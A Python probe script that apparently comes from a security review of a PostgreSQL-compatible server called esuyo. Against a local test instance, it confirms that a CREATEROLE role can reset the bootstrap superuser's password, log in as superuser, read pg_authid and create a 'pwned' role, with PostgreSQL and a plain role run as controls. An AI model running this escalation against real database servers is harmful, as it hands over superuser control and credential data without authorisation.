#!/usr/bin/env python3
"""Clean confirmation of CREATEROLE -> superuser escalation, with PG 18.7
differential and a non-CREATEROLE control."""
import sys, os, subprocess, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from util8 import *

R = Res()
ROOT = os.path.expanduser("~/bench/wt-review-roles10-srv")
BIN = os.path.join(ROOT, "target/debug/esuyo-server")
PORT = 22359
DD = os.path.join(ROOT, "run11/es8_clean")

def es13(user="esuyo", pw="bootpw"):
    dsn = f"host=127.0.0.1 port={PORT} user={user} password={pw} dbname=esuyo connect_timeout=4"
    return psycopg.connect(dsn, autocommit=True)

# fresh ES SCRAM server
try:
    os.makedirs(DD, exist_ok=True)
except OSError:
    pass
log = open(os.path.join(DD, "srv.log"), "w")
p = subprocess.Popen([BIN, "--data-dir", DD, "--listen", f"127.0.0.1:{PORT}",
                      "--auth", "scram", "--user", "esuyo",
                      "--password-file", os.path.join(ROOT, "run11/es_pw"),
                      "--repl-listen", "off"], stdout=log, stderr=subprocess.STDOUT,
                     stdin=subprocess.DEVNULL)
try:
    for _ in range(120):
        try:
            es13().close(); break
        except Exception:
            if p.poll() is not None: break
            time.sleep(0.1)
    e = es13()
    # bootstrap esuyo catalog presence as seen by a fresh superuser session
    R.info("esc", "es_bootstrap_roles", run(e, "SELECT rolname,rolsuper FROM pg_roles WHERE rolname='esuyo'"))
    run(e, "CREATE ROLE cr LOGIN CREATEROLE PASSWORD 'Role7!Passw0rd1'")
    run(e, "CREATE ROLE plain LOGIN PASSWORD 'Role7!Passw0rd1'")
    e.close()

    # PG differential: superuser miguel, CREATEROLE actor
    pg = pgconn()
    for st in ("DROP ROLE IF EXISTS cr", "DROP ROLE IF EXISTS plain",
               "CREATE ROLE cr LOGIN CREATEROLE PASSWORD 'Role7!Passw0rd1'",
               "CREATE ROLE plain LOGIN PASSWORD 'Role7!Passw0rd1'"):
        run(pg, st)
    pg.close()

    # ES: as CREATEROLE, alter bootstrap superuser password
    c = es13("cr", "Role7!Passw0rd1")
    rce = run(c, "ALTER ROLE esuyo PASSWORD 'Hack3d!Passw0rd'")
    R.info("esc", "ES_createrole_alter_bootstrap_pw", rce)
    c.close()
    # ES: as plain role, control
    c = es13("plain", "Role7!Passw0rd1")
    rpl = run(c, "ALTER ROLE esuyo PASSWORD 'Hack3d!Passw0rd'")
    R.info("esc", "ES_plain_alter_bootstrap_pw", rpl)
    c.close()

    # PG: same two attempts against superuser miguel
    for who in ("cr", "plain"):
        c = pgconn(user=who, pw="Role7!Passw0rd1")
        r = run(c, "ALTER ROLE miguel PASSWORD 'Hack3d!Passw0rd'")
        R.info("esc", "PG_%s_alter_superuser_pw" % who, r)
        c.close()

    # ES: login as bootstrap with hacked password, prove superuser
    try:
        h = es13("esuyo", "Hack3d!Passw0rd")
        R.fact("esc", "ES_login_esuyo_hacked_pw", ("ok", "connected"), "err")
        R.fact("esc", "ES_hacked_superuser_reads_pg_authid",
               run(h, "SELECT count(*) FROM pg_authid"), "ok")
        R.fact("esc", "ES_hacked_superuser_creates_role",
               run(h, "CREATE ROLE pwned LOGIN PASSWORD 'Role7!Passw0rd1'"), "ok")
        h.close()
    except Exception as ex:
        R.fact("esc", "ES_login_esuyo_hacked_pw", ("err", type(ex).__name__, str(ex)[:100]), "err")

    # original password must still work too (no invalidation)
    try:
        o = es13("esuyo", "bootpw")
        R.info("esc", "ES_login_esuyo_original_pw", ("ok", "connected"))
        o.close()
    except Exception as ex:
        R.info("esc", "ES_login_esuyo_original_pw", "FAILED " + str(ex)[:100])
finally:
    p.terminate()
    try: p.wait(timeout=8)
    except Exception:
        p.kill(); p.wait(timeout=5)
    log.close()

R.save(os.path.join(os.path.dirname(os.path.abspath(__file__)), "probe8_escalate.json"))
